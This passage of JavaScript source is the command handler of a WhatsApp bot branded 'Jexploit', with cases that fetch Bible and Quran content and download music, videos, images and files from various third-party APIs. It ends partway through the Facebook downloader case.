16. 2 Timothy
17. Titus
18. Philemon
19. Hebrews
20. James
21. 1 Peter
22. 2 Peter
23. 1 John
24. 2 John
25. 3 John
26. Jude
27. Revelation


💢 ${global.botname} 💢
`;

        // Remplacer ce lien par l'URL de l'image que tu m'enverras
        const imageUrl = "https://files.catbox.moe/ptpl5c.jpeg"; // Remplace "TON_LIEN_IMAGE_ICI" par ton lien d'image

        // Vérifier si le message de la commande est correctement reçu
        if (!m.chat) {
            return reply("❌ *An error occurred: Invalid chat.*");
        }

        // Envoi de la réponse avec l'image et la liste des livres de la Bible
        await conn.sendMessage(m.chat, {
            image: { url: imageUrl },
            caption: `📖 *BIBLE LIST Jexploit*:\n\n` +
                     `Here is the complete list of books in the Bible:\n\n` +
                     bibleList.trim() // Ajout du texte des livres de la Bible
        }, { quoted: mek });
    } catch (error) {
        console.error(error);
        reply(mess.error);
    }
}
break
case "quran": {
try {
            const surahNumber = parseInt(text.trim());
            
            if (!text || isNaN(surahNumber)) {
                await conn.sendMessage(m.chat, { text: "Usage: .quran <surah_number>\nExample: .quran 1" });
                return;
            }

            const url = `https://apis.davidcyril.name.ng/quran?surah=${surahNumber}`;
            const res = await fetch(url);
            const data = await res.json();

            if (!data.success) {
                await conn.sendMessage(m.chat, { text: "Could not fetch Surah. Please try another number." });
                return;
            }

            const { number, name, type, ayahCount, tafsir, recitation } = data.surah;

            let replyText = `📖 *${name.english}* (${name.arabic})\n`;
            replyText += `Number: ${number} | Type: ${type} | Ayahs: ${ayahCount}\n\n`;
            replyText += `Tafsir: ${tafsir.id}`;

            await conn.sendMessage(m.chat, { text: replyText });

            await conn.sendMessage(m.chat, {
                audio: { url: recitation },
                mimetype: "audio/mpeg",
                mp3: true
            }, { quoted: m });

        } catch (err) {
            await conn.sendMessage(m.chat, { text: "Error fetching Surah. Try again later." });
            console.error("Quran command error:", err.message);
        }
}
break
case 'surahlist':
case 'listsurah': {
    await reply('Fetching the list of Surahs... Please wait...');
    await conn.sendMessage(m.chat, { react: { text: '📖', key: m.key } });

    try {
        const apiUrl = `${global.api}/surahlist`;
        const response = await axios.get(apiUrl, { timeout: 15000 });

        if (!response.data?.status || !response.data?.result?.data) {
            throw new Error('Invalid API response');
        }

        const surahs = response.data.result.data;
        let listText = '*List of Surahs (114)*\n\n';
        surahs.forEach(s => {
            const num = s.number;
            const nameEn = s.name.english;
            const transl = s.name.translation;
            listText += `${num}. ${nameEn} (${transl})\n`;
        });

        // Trim trailing newline
        listText = listText.trim();

        // Send the list
        await conn.sendMessage(m.chat, {
            text: listText,
            contextInfo: {
                externalAdReply: {
                    title: `${global.botname} Quran List`,
                    body: `Powered by Kelvin Tech`,
                    thumbnail: peler, // Use existing thumbnail
                    mediaType: 1,
                    renderLargerThumbnail: false
                }
            }
        }, { quoted: m });

        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('Surahlist API Error:', error.message);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        reply('❌ Failed to fetch the surah list. Please try again later.');
    }
    
}
break
case 'play3': {
    if (!text) return reply(`Example: ${prefix}play3 kunsi by vyroota`);

    try {
        await conn.sendMessage(m.chat, {
            react: { text: '🔍', key: m.key }
        });

        await fetchMp3(conn, m.chat, m);

    } catch (error) {
        console.error('Song command error:', error);
        reply(`❌ Error: ${error.message}`);
    }
}
break
case 'play2': {
    await playCommand(conn, m.chat, m, args);
    
}
break
case "ringtone": {
    try {
        const query = args.join(" ");
        if (!query) {
            return reply("Please provide a search query! Example: .ringtone Suna");
        }

        await reply(`🔍 *Searching for "${query}" ringtones...*`);

        // First Priority: Discard API
        const searchUrl = `https://discardapi.dpdns.org/api/dl/ringtone?apikey=guru&title=${encodeURIComponent(query)}`;
        const response = await axios.get(searchUrl, { timeout: 30000 });
        
        if (response.data?.result && response.data.result.length > 0) {
            const ringtones = response.data.result;
            const randomRingtone = ringtones[Math.floor(Math.random() * ringtones.length)];
            
            await conn.sendMessage(
                from,
                {
                    audio: { url: randomRingtone.url || randomRingtone.dl_link },
                    mimetype: "audio/mpeg",
                    fileName: `${randomRingtone.title || query}.mp3`,
                },
                { quoted: m }
            );
            return;
        }
        
        // Fallback: Dark Yasiya API
        const { data } = await axios.get(`https://www.dark-yasiya-api.site/download/ringtone?text=${encodeURIComponent(query)}`, { timeout: 15000 });

        if (!data.status || !data.result || data.result.length === 0) {
            return reply("No ringtones found for your query. Please try a different keyword.");
        }

        const randomRingtone = data.result[Math.floor(Math.random() * data.result.length)];

        await conn.sendMessage(
            from,
            {
                audio: { url: randomRingtone.dl_link },
                mimetype: "audio/mpeg",
                fileName: `${randomRingtone.title}.mp3`,
            },
            { quoted: m }
        );
        
    } catch (error) {
        console.error("Error in ringtone command:", error);
        reply("❌ *Error fetching ringtone.*\nPlease try again later.");
    }
    
}
break
case 'song':  
case 'ytmp3': {
    if (!text) return reply('*Please provide a song name or YouTube URL!*');
        await conn.sendMessage(m.chat, { react: { text: '🎵', key: m.key } });

        try {
            let videoUrl = text;
            let title = 'audio';

            // Turn a song name into a real YouTube URL first
            if (!/youtube\.com|youtu\.be/i.test(text)) {
                const search = await yts(text);
                const v = search?.videos?.[0];
                if (!v) throw new Error('No results found for that song');
                videoUrl = v.url;
                title = v.title;
            }

            const audioResult = await fetchMp3DownloadUrl(videoUrl);
if (!audioResult?.url) throw new Error('No audio URL returned');
title = audioResult.title || title;

            await conn.sendMessage(m.chat, {
                audio: { url: audioResult.url },
                mimetype: 'audio/mpeg',
                fileName: `${title.replace(/[^\w\s]/gi, '')}.mp3`,
                ptt: false
            }, { quoted: m });

            await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
        } catch (error) {
            console.error('song command failed:', error);
            await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
            reply(`Error: ${error.message}`);
        }
}
break
case 'playdoc':
case 'songdoc':
case 'musicdoc': {
    if (!text) return reply('*Please provide a song name!*');

    await conn.sendMessage(m.chat, { react: { text: '🎵', key: m.key } });

    try {
        const audioResult = await fetchMp3DownloadUrl(text);

        if (!audioResult?.url) {
            throw new Error('No audio URL returned');
        }

        // Best-effort title lookup for the filename
        let title = 'audio';
        try {
            const search = await yts(text);
            if (search?.videos?.length) title = search.videos[0].title;
        } catch (_) {}

        await conn.sendMessage(m.chat, {
            document: { url: audioResult.url },
            mimetype: 'audio/mpeg',
            fileName: `${title.replace(/[^\w\s]/gi, '')}.mp3`,
            caption: `📄 *${title}*\n\n> ${global.wm || global.botname || 'Bot'}`
        }, { quoted: m });

        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('playdoc command failed:', error);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        reply(`Error: ${error.message}`);
    }
    
}
break;
case "play": {
    await playCommand2(conn, m.chat, m, args, buttonHandler);
    break;
}
case 'song2': {
const query = args.join(' ').trim();
        if (!query) return reply(`*📌 Example: ${prefix}song2 Kunsi by Vyroota*`);

        await conn.sendMessage(m.chat, { react: { text: '🎵', key: m.key } });

        try {
            let videoUrl = query;
            let title = null;
            let thumbnail = null;

            // Turn a song name into a real YouTube URL first
            if (!/youtube\.com|youtu\.be/i.test(query)) {
                const { videos } = await yts(query);
                if (!videos?.length) {
                    await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
                    return reply(`❌ No results found for "${query}"`);
                }
                videoUrl = videos[0].url;
                title = videos[0].title;
                thumbnail = videos[0].thumbnail;
            }

            // PrinceTech ytmp3 API only
            if (!global.PriceApi || !global.PriceKey) {
    throw new Error('PriceApi / PriceKey is not set in developer.js');
}

        const { data } = await axios.get(`${String(global.PriceApi).replace(/\/+$/, '')}/downloader/ytmp3`, {
    params: { apikey: global.PriceKey, url: videoUrl },
    timeout: 60000
});

            const r = data?.result;
            const audioUrl = r?.download_url || r?.downloadUrl;
            if (!data?.success || !audioUrl) {
                throw new Error('PrinceTech API returned no audio link');
            }

            title = title || r.title || 'YouTube Audio';
            thumbnail = thumbnail || r.thumbnail || null;
            const safeName = title.replace(/[^\w\s]/gi, '').trim() || 'audio';

            if (thumbnail) {
                await conn.sendMessage(m.chat, {
                    image: { url: thumbnail },
                    caption: `🎵 *${title}*\n\n🎧 *Quality:* ${r.quality || '128kbps'}\n\n⌛ *Downloading audio...*`
                }, { quoted: m });
            }

            await conn.sendMessage(m.chat, {
                audio: { url: audioUrl },
                mimetype: 'audio/mpeg',
                fileName: `${safeName}.mp3`,
                ptt: false
            }, { quoted: m });

            await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
        } catch (error) {
            console.error('song2 command failed:', error);
            await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
            reply(`❌ Error: ${error.message}`);
        }
}
break 
case "spotify": {
    if (!text) return reply("🎵 *SPOTIFY DOWNLOADER*\n\n📝 *Example:* .spotify Sekkle down by Beenie Gunter");

    await reply("🔍 *Searching for the song on Spotify...*");
    await conn.sendMessage(m.chat, { react: { text: "🔍", key: m.key } });

    try {
        const searchRes = await axios.get(`https://api.nexray.eu.cc/downloader/spotifyplay?q=${encodeURIComponent(text)}`);
        const searchData = searchRes.data;

        if (!searchData.status || !searchData.result) {
            return reply("🚫 *Song not found on Spotify.*\n\nPlease check the song name and try again.");
        }

        const result = searchData.result;
        const title = result.title;
        const artist = result.artist;
        const duration = result.duration;
        const thumbnail = result.thumbnail;
        const downloadUrl = result.download_url;

        // Send song info with thumbnail
        await conn.sendMessage(m.chat, {
            image: { url: thumbnail },
            caption: `🎵 *${title}*\n👤 *Artist:* ${artist}\n⏱️ *Duration:* ${duration}\n\n📥 *Downloading audio, please wait...*`
        }, { quoted: m });

        // Download audio directly
        const audioRes = await axios.get(downloadUrl, { responseType: 'arraybuffer' });
        const audioBuffer = Buffer.from(audioRes.data);
        
        // Send as audio message (playable in chat)
        await conn.sendMessage(m.chat, {
            audio: audioBuffer,
            mimetype: 'audio/mpeg',
            fileName: `${title.replace(/[^a-zA-Z0-9]/g, '_')}.mp3`,
            ptt: false,
            caption: `✅ *Downloaded successfully!*\n\n🎵 *${title}*\n👤 *${artist}*\n⏱️ *${duration}*\n\n🎧 *Enjoy your music!*`
        }, { quoted: m });

        // Success reaction
        await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });

    } catch (error) {
        console.error('Spotify error:', error);
        reply("❌ *Error downloading song.*\n\nPlease try again later.");
        await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
    }
    
    
}
break
case 'ytmp4':
case 'video2': {
    if (!text) return reply('🎥 *Video Downloader*\n\nPlease provide a song name or YouTube URL!\n\n📝 *Example:* `.video Kunsi by Vyroota`');

    await conn.sendMessage(m.chat, { react: { text: '⏳', key: m.key } });

    try {
        let videoUrl = text;
        let videoTitle = "";
        let videoThumbnail = "";

        // If it's a search query (not a link), find the YouTube URL first
        if (!/youtu\.?be/.test(text)) {
            const search = await yts(text);
            if (!search || search.all.length === 0) {
                await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
                return reply('❌ *No videos found for your query.*\n\nTry different keywords.');
            }
            const video = search.all[0];
            videoUrl = video.url;
            videoTitle = video.title;
            videoThumbnail = video.thumbnail;
        }

        // 1. Fetch from Drex ytmp4 API
        const apiUrl = `https://api.drextrash.online/downloader/ytmp4?url=${encodeURIComponent(videoUrl)}`;
        const { data } = await axios.get(apiUrl, {
            timeout: 60000,
            headers: {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
            }
        });

        // Validate response shape
        if (!data?.status || !data?.result?.downloadUrl) {
            await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
            return reply('❌ Failed to fetch video from Drex API.');
        }

        const r = data.result;
        const videoDownloadUrl = r.downloadUrl;
        const finalTitle = r.title || videoTitle || 'YouTube Video';
        const safeName = finalTitle.replace(/[^\w\s]/gi, '').trim() || 'video';
        const qualityText = r.quality ? `\n🎬 *Quality:* ${r.quality}` : '';
        const sizeText = r.size_label ? `\n📦 *Size:* ${r.size_label}` : '';

        // 2. Send thumbnail preview
        if (r.thumbnail || videoThumbnail) {
            await conn.sendMessage(m.chat, {
                image: { url: r.thumbnail || videoThumbnail },
                caption: `🎬 *${finalTitle}*${qualityText}${sizeText}\n\n📥 *Downloading video, please wait...*`
            }, { quoted: m });
        } else {
            await conn.sendMessage(m.chat, {
                text: `🎬 *${finalTitle}*${qualityText}${sizeText}\n\n📥 *Downloading video, please wait...*`
            }, { quoted: m });
        }

        // 3. Download the video manually to bypass host blocks
        console.log('Downloading video buffer from Drex...');
        const response = await axios.get(videoDownloadUrl, {
            responseType: 'arraybuffer',
            timeout: 180000, // 3 minutes timeout for larger videos
            headers: {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
            }
        });

        const videoBuffer = Buffer.from(response.data);

        if (videoBuffer.length < 50000) {
            throw new Error("Downloaded file is too small, possibly blocked by the host.");
        }

        // 4. Send the local buffer
        await conn.sendMessage(m.chat, {
            video: videoBuffer,
            mimetype: 'video/mp4',
            fileName: `${safeName}.mp4`,
            caption: `✅ *Video ready!*\n\n🎬 *${finalTitle}*${qualityText}\n\n🎉 *Enjoy watching!*`
        }, { quoted: m });

        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('Video command failed:', error.message);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        reply(`❌ Error: ${error.message}`);
    }
    
}
break
case "video": {
    if (!text) return reply('🎥 *Video Downloader*\n\nPlease provide a song name or YouTube URL!\n\n📝 *Example:* `.video Kunsi by Vyroota`');

    try {
        let videoUrl = text;
        let videoData;
        let videoTitle = "";
        let videoThumbnail = "";

        // Searching reaction
        await conn.sendMessage(m.chat, {
            react: { text: '🎬', key: m.key }
        });

        // YouTube URL or search term?
        if (text.includes('youtube.com/') || text.includes('youtu.be/')) {
            videoUrl = text;
            videoData = await fetchVideoDownloadUrl(videoUrl);
        } else {
            const search = await yts(text);
            if (!search || search.all.length === 0) {
                return reply('❌ *No videos found for your query.*\n\nTry different keywords.');
            }

            const video = search.all[0];
            videoUrl = video.url;
            videoTitle = video.title;
            videoThumbnail = video.thumbnail;
            videoData = await fetchVideoDownloadUrl(videoUrl);
        }

        // fetchVideoDownloadUrl returns { url, quality, title }
        if (!videoData?.url) throw new Error('No video URL returned');

        const finalTitle = videoData.title || videoTitle || 'Your video';
        const quality = videoData.quality ? `\n🎬 *Quality:* ${videoData.quality}` : '';

        // Info message with thumbnail (if we have one)
        if (videoThumbnail) {
            await conn.sendMessage(m.chat, {
                image: { url: videoThumbnail },
                caption: `🎬 *${finalTitle}*${quality}\n\n📥 *Processing video, please wait...*`
            }, { quoted: m });
        } else {
            await conn.sendMessage(m.chat, {
                text: `🎬 *${finalTitle}*${quality}\n\n📥 *Processing video, please wait...*`
            }, { quoted: m });
        }

        // ✅ Send the video directly via URL (No buffer, no crashes)
         const tooBig = videoData.size && videoData.size > 40 * 1024 * 1024;
const fileName = `${finalTitle.replace(/[^\w\s]/gi, '')}.mp4`;

await conn.sendMessage(m.chat, tooBig
    ? { document: { url: videoData.url }, mimetype: 'video/mp4', fileName, caption: `🎬 *${finalTitle}*` }
    : { video: { url: videoData.url }, mimetype: 'video/mp4', fileName, caption: `✅ *Video ready!*\n\n🎬 *${finalTitle}*` },
  { quoted: m });

        // Success reaction
        await conn.sendMessage(m.chat, {
            react: { text: '✅', key: m.key }
        });

    } catch (error) {
        console.error('Video command failed:', error);
        reply(`❌ *Error fetching video.*\n\nPlease try again later.`);

        await conn.sendMessage(m.chat, {
            react: { text: '❌', key: m.key }
        });
    }
}
break;
case 'checkapikey': {
    const args = body.trim().split(/\s+/);
    args.shift();
    const apiKey = args.join(' ');
    
    if (!apiKey) {
        return reply("Please provide an API key to check.\n\nExample: !checkapikey prince");
    }
    
    try {
        const apiUrl = `https://api.princetechn.com/checkapikey?apikey=${encodeURIComponent(apiKey)}`;
        const { data } = await axios.get(apiUrl, { timeout: 10000 });
        
        if (data && data.success && data.result) {
            const result = data.result;
            const resultText = `API Key Status\n\nKey: ${result.apikey}\nUsername: ${result.username}\nPlan: ${result.plan}\nLimit: ${result.limit}\nUsed: ${result.used}\nRemaining: ${result.remainingLimit}\nRegistered: ${result.registeredDate}\nExpiry: ${result.expiryDate}\n\n${result.customMessage}`;
            reply(resultText);
        } else {
            reply("Failed to check API key status. Please make sure your API key is valid.");
        }
    } catch (error) {
        console.error('CheckAPI error:', error.message);
        reply("Error checking API key. Please try again later!");
    }
    
}
break
case "ytstalk": {
try {
    if (!q) {
      return reply("❌ Please provide a valid YouTube channel username or ID.");
    }

    await conn.sendMessage(from, {
      react: { text: "⏳", key: m.key }
    });

    const apiUrl = `https://delirius-apiofc.vercel.app/tools/ytstalk?channel=${encodeURIComponent(q)}`;
    const { data } = await axios.get(apiUrl);

    if (!data || !data.status || !data.data) {
      return reply("⚠️ Failed to fetch YouTube channel details. Ensure the username or ID is correct.");
    }

    const yt = data.data;
    const caption = `╭━━━〔 *YOUTUBE STALKER* 〕━━━⊷\n`
      + `┃👤 *Username:* ${yt.username}\n`
      + `┃📊 *Subscribers:* ${yt.subscriber_count}\n`
      + `┃🎥 *Videos:* ${yt.video_count}\n`
      + `┃🔗 *Channel Link:* (${yt.channel})\n`
      + `╰━━━⪼\n\n`
      + `> ᴘᴏᴡᴇʀᴇᴅ ʙʏ Jexploit`;

    await conn.sendMessage(from, {
      image: { url: yt.avatar },
      caption: caption
    }, { quoted: m });

  } catch (error) {
    console.error("Error:", error);
    reply(mess.error);
  }
}
break
case "download": {
if (!text) return reply('Enter download URL');
    
    try {
      let res = await fetch(text, { method: 'GET', redirect: 'follow' });
      let contentType = res.headers.get('content-type');
      let buffer = await res.buffer();
      let extension = contentType.split('/')[1]; 
      let filename = res.headers.get('content-disposition')?.match(/filename="(.*)"/)?.[1] || `download-${Math.random().toString(36).slice(2, 10)}.${extension}`;

      let mimeType;
      switch (contentType) {
        case 'audio/mpeg':
          mimeType = 'audio/mpeg';
          break;
        case 'image/png':
          mimeType = 'image/png';
          break;
        case 'image/jpeg':
          mimeType = 'image/jpeg';
          break;
        case 'application/pdf':
          mimeType = 'application/pdf';
          break;
        case 'application/zip':
          mimeType = 'application/zip';
          break;
        case 'video/mp4':
          mimeType = 'video/mp4';
          break;
        case 'video/webm':
          mimeType = 'video/webm';
          break;
        case 'application/vnd.android.package-archive':
          mimeType = 'application/vnd.android.package-archive';
          break;
        default:
          mimeType = 'application/octet-stream';
      }

      conn.sendMessage(m.chat, { document: buffer, mimetype: mimeType, fileName: filename }, { quoted: m });
    } catch (error) {
      reply(`Error downloading file: ${error.message}`);
    }
}
break
case "gdrive": {
if (!text) return reply("*Please provide a Google Drive file URL*");

    try {
      let response = await fetch(`${global.mess.siputzx}/api/d/gdrive?url=${encodeURIComponent(text)}`);
      let data = await response.json();

      if (response.status !== 200 || !data.status || !data.data) {
        return reply("*Please try again later or try another command!*");
      } else {
        const downloadUrl = data.data.download;
        const filePath = path.join(__dirname, `${data.data.name}`);

        const writer = fs.createWriteStream(filePath);
        const fileResponse = await axios({
          url: downloadUrl,
          method: 'GET',
          responseType: 'stream'
        });

        fileResponse.data.pipe(writer);

        writer.on('finish', async () => {
          await conn.sendMessage(m.chat, {
            document: { url: filePath },
            fileName: data.data.name,
            mimetype: fileResponse.headers['content-type']
          });

          fs.unlinkSync(filePath);
        });

        writer.on('error', (err) => {
          console.error('Error downloading the file:', err);
          reply("An error occurred while downloading the file.");
        });
      }
    } catch (error) {
      console.error('Error fetching Google Drive file details:', error);
      reply(mess.error);
    }
}
break
case "image":
case "img":
case "pinterest": {
if (!text) return reply("*Please provide a search query*");

    try {
      let response = await fetch(`https://api.vreden.my.id/api/pinterest?query=${encodeURIComponent(text)}`);
      let data = await response.json();

      if (response.status !== 200 || !data.result || data.result.length === 0) {
        return reply("*No images found or API error. Please try again later or try another query!*");
      } else {
        const images = data.result.slice(0, 5);

        for (const imageUrl of images) {
          await conn.sendMessage(m.chat, {
            image: { url: imageUrl },
            caption: `Search: ${text}`,
          });
          await new Promise(resolve => setTimeout(resolve, 500)); 
        }
      }
    } catch (error) {
      console.error('Error fetching images:', error);
      reply(mess.error);
    }
}
break
case 'instagram':
case 'ig':
case 'igdl': {
   const url = args[0] || text?.trim();

        if (!url) {
            return reply(`*Please provide an Instagram URL.*`);
        }

        if (!url.includes('instagram.com') && !url.includes('instagr.am')) {
            return reply('❌ *Please provide a valid Instagram URL.*');
        }

        try {
            await conn.sendMessage(m.chat, { react: { text: '⏳', key: m.key } });

            if (!global.PriceApi || !global.PriceKey) {
                throw new Error('PriceApi / PriceKey is not set in developer.js');
            }

            const apiUrl = `${String(global.PriceApi).replace(/\/+$/, '')}/downloader/instadl`;
            const { data } = await axios.get(apiUrl, {
                params: { apikey: global.PriceKey, url },
                timeout: 60000,
                headers: {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
                }
            });

            const r = data?.result;
            const downloadUrl = r?.download_url || r?.downloadUrl || r?.url;

            if (!data?.success || !downloadUrl) {
                await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
                return reply('❌ Failed to fetch Instagram media. Please check the URL and try again.');
            }

            // Try sending as video
            try {
                await conn.sendMessage(m.chat, {
                    video: { url: downloadUrl },
                    mimetype: 'video/mp4',
                    fileName: `instagram_${Date.now()}.mp4`,
                    caption: `✅ *Instagram Media Downloaded*\n\n📥 Via ${global.botname || 'Jexploit'}`
                }, { quoted: m });
            } catch (videoErr) {
                // Fallback: send as document if video fails
                console.log('Sending as document fallback...');
                await conn.sendMessage(m.chat, {
                    document: { url: downloadUrl },
                    mimetype: 'video/mp4',
                    fileName: `instagram_${Date.now()}.mp4`,
                    caption: `✅ *Instagram Media Downloaded*\n\n📥 Via ${global.botname || 'Jexploit'}`
                }, { quoted: m });
            }

            await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

        } catch (error) {
            console.error('Instagram Download Error:', error.message);
            await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
            reply(`❌ Error downloading from Instagram: ${error.message}`);
        }
} 
break
case "xnxx": {
        // Adult content: private chat only (delete this line to allow groups)
        if (m.chat.endsWith('@g.us')) return reply('🔞 *This command only works in private chat.*');

        const url = args[0];
        if (!url) return reply(`*Please provide an XNXX link!*`);
        if (!/xnxx\./i.test(url)) return reply('*Please provide a valid XNXX URL*.');

        try {
            await conn.sendMessage(m.chat, { react: { text: '🔞', key: m.key } });

            if (!global.PriceApi || !global.PriceKey) {
                throw new Error('PriceApi / PriceKey is not set in developer.js');
            }

            const { data } = await axios.get(`${String(global.PriceApi).replace(/\/+$/, '')}/downloader/xnxxdl`, {
                params: { apikey: global.PriceKey, url },
                timeout: 60000
            });

            const r = data?.result;
            const quality = r?.files?.high ? '360p' : '240p';
            const videoLink = r?.files?.high || r?.files?.low;
            if (!data?.success || !videoLink) {
                throw new Error('PrinceTech returned no video link');
            }

            const title = r.title || 'Video';

            // Duration "659" (seconds) -> 10:59
            const secs = parseInt(r.duration, 10) || 0;
            const duration = secs ? `${Math.floor(secs / 60)}:${String(secs % 60).padStart(2, '0')}` : 'N/A';

            // "FifiFoxxFantasies Studio\n11min\n -  \n1080p" -> first line is the studio
            const studio = String(r.info || '').split('\n').map(s => s.trim()).filter(s => s && s !== '-')[0] || 'N/A';

            // This API doesn't give a file size: ask the server, else estimate from the length
            let sizeMB = 0;
            try {
                const head = await axios.head(videoLink, { timeout: 15000, headers: { 'User-Agent': 'Mozilla/5.0' } });
                sizeMB = (Number(head.headers['content-length']) || 0) / 1048576;
            } catch (_) {}
            if (!sizeMB && secs) sizeMB = (secs / 60) * (quality === '360p' ? 5 : 3);

            const card =
                `🔞 *${title}*\n\n` +
                `🎬 *Studio:* ${studio}\n` +
                `⏱ *Duration:* ${duration}\n` +
                `📺 *Quality:* ${quality}\n` +
                `📦 *Size:* ${sizeMB ? '~' + sizeMB.toFixed(1) + ' MB' : 'N/A'}\n\n` +
                `${global.wm}`;

            await conn.sendMessage(m.chat, { text: card }, { quoted: m });

            // Too big to send
            if (sizeMB > 150) {
                await conn.sendMessage(m.chat, { react: { text: '⚠️', key: m.key } });
                return reply('⚠️ *This video is too large to send here. Use the direct link above.*');
            }

            const fileName = `${title.replace(/[^\w\s]/gi, '').trim().slice(0, 60) || 'video'}.mp4`;

            // Over 40 MB goes as a document, otherwise as a normal video
            await conn.sendMessage(m.chat, sizeMB > 40
                ? { document: { url: videoLink }, mimetype: 'video/mp4', fileName }
                : { video: { url: videoLink }, mimetype: 'video/mp4', fileName },
            { quoted: m });

            await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
        } catch (error) {
            console.error('xnxx error:', error.message);
            await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
            reply('❌ Error fetching the video. Check the link and try again.');
        }
}
break
case "xvideos": {
        // Adult content: private chat only (delete this line to allow groups)
        if (m.chat.endsWith('@g.us')) return reply('🔞 *This command only works in private chat.*');

        const url = args[0];
        if (!url) return reply(`*Please provide an XVideos link!*`);
        if (!/xvideos\.com/i.test(url)) return reply('*Please provide a valid XVideos URL*.');

        try {
            await conn.sendMessage(m.chat, { react: { text: '🔞', key: m.key } });

            if (!global.PriceApi || !global.PriceKey) {
                throw new Error('PriceApi / PriceKey is not set in developer.js');
            }

            const { data } = await axios.get(`${String(global.PriceApi).replace(/\/+$/, '')}/downloader/xvideosdl`, {
                params: { apikey: global.PriceKey, url },
                timeout: 60000
            });

            const r = data?.result;
            if (!data?.success || !r?.download_url) {
                throw new Error('PrinceTech returned no video link');
            }

            // "16.54 MB" -> size in MB
            const sm = String(r.size || '').match(/([\d.]+)\s*(KB|MB|GB)/i);
            const sizeMB = sm ? parseFloat(sm[1]) * ({ kb: 1 / 1024, mb: 1, gb: 1024 }[sm[2].toLowerCase()]) : 0;

            const title = r.title || 'Video';
            const card =
                `🔞 *${title}*\n\n` +
                `👁 *Views:* ${r.views || 'N/A'}\n` +
                `👍 *Likes:* ${r.likes || 'N/A'}   👎 *Dislikes:* ${r.dislikes || 'N/A'}\n` +
                `📦 *Size:* ${r.size || 'N/A'}\n\n` +
                `${global.wm}`;

            await conn.sendMessage(m.chat, { text: card }, { quoted: m });

            // Too big to send
            if (sizeMB > 150) {
                await conn.sendMessage(m.chat, { react: { text: '⚠️', key: m.key } });
                return reply('⚠️ *This video is too large to send here. Use the direct link above.*');
            }

            const fileName = `${title.replace(/[^\w\s]/gi, '').trim().slice(0, 60) || 'video'}.mp4`;

            // Over 40 MB goes as a document, otherwise as a normal video
            await conn.sendMessage(m.chat, sizeMB > 40
                ? { document: { url: r.download_url }, mimetype: 'video/mp4', fileName }
                : { video: { url: r.download_url }, mimetype: 'video/mp4', fileName },
            { quoted: m });

            await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
        } catch (error) {
            console.error('xvideos error:', error.message);
            await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
            reply('❌ Error fetching the video. Check the link and try again.');
        }
}
break
case 'gitclone': {
if (!text) return reply("*Please provide gitHub repository link*")
let regex = /(?:https|git)(?::\/\/|@)github\.com[\/:]([^\/:]+)\/(.+)/i
if (!regex.test(text)) return reply("*Invalid link*")
try {
    let [, user, repo] = args[0].match(regex) || []
    repo = repo.replace(/.git$/, '')
    let url = `https://api.github.com/repos/${user}/${repo}/zipball`
    let filename = (await fetch(url, {method: 'HEAD'})).headers.get('content-disposition').match(/attachment; filename=(.*)/)[1]
    conn.sendMessage(m.chat, { document: { url: url }, mimetype: 'application/zip', fileName: `${filename}`}, { quoted : m })
} catch (e) {
await reply(`*Error! Repository Not Found*`)
}}
break
case 'mf':
case 'mediafire': {
    const url = args[0];
    if (!url) return reply(`*Please provide mediafire url!*`);

    try {
        const apiUrl = `https://apis.davidcyril.name.ng/mediafire?url=${encodeURIComponent(url)}`;
        const response = await axios.get(apiUrl);

        if (!response.data?.downloadLink) {
            return reply(`Failed to fetch file.`);
        }

        const { fileName, downloadLink, size } = response.data;

        await conn.sendMessage(m.chat, {
            document: { url: downloadLink },
            fileName: fileName,
            mimetype: 'application/octet-stream',
            caption: `📁 ${fileName}\n📦 Size: ${size}`
        }, { quoted: m });

    } catch (error) {
        console.error('MediaFire error:', error.message);
        reply(`Error: ${error.message}`);
    }
   
}
break
case "itunes": {
if (!text) return reply("*Please provide a song name*");
    
    try {
      let res = await fetch(`https://api.popcat.xyz/itunes?q=${encodeURIComponent(text)}`);
      if (!res.ok) {
        throw new Error(`*API request failed with status ${res.status}*`);
      }
      let json = await res.json();
      let songInfo = `*Song Information:*\n
 • *Name:* ${json.name}\n
 • *Artist:* ${json.artist}\n
 • *Album:* ${json.album}\n
 • *Release Date:* ${json.release_date}\n
 • *Price:* ${json.price}\n
 • *Length:* ${json.length}\n
 • *Genre:* ${json.genre}\n
 • *URL:* ${json.url}`;
     
      if (json.thumbnail) {
        await conn.sendMessage(
          m.chat,
          { image: { url: json.thumbnail }, caption: songInfo },
          { quoted: m }
        );
      } else {
        reply(songInfo);
      }
    } catch (error) {
      console.error(error);
      reply(mess.error);
    }
}
break       
case 'fb':
case 'facebook': {
   const url = args[0] || text?.trim();

        if (!url) {
            return reply('*Please provide a Facebook URL*');
        }

        if (!url.includes('facebook.com') && !url.includes('fb.watch') && !url.includes('fb.me')) {
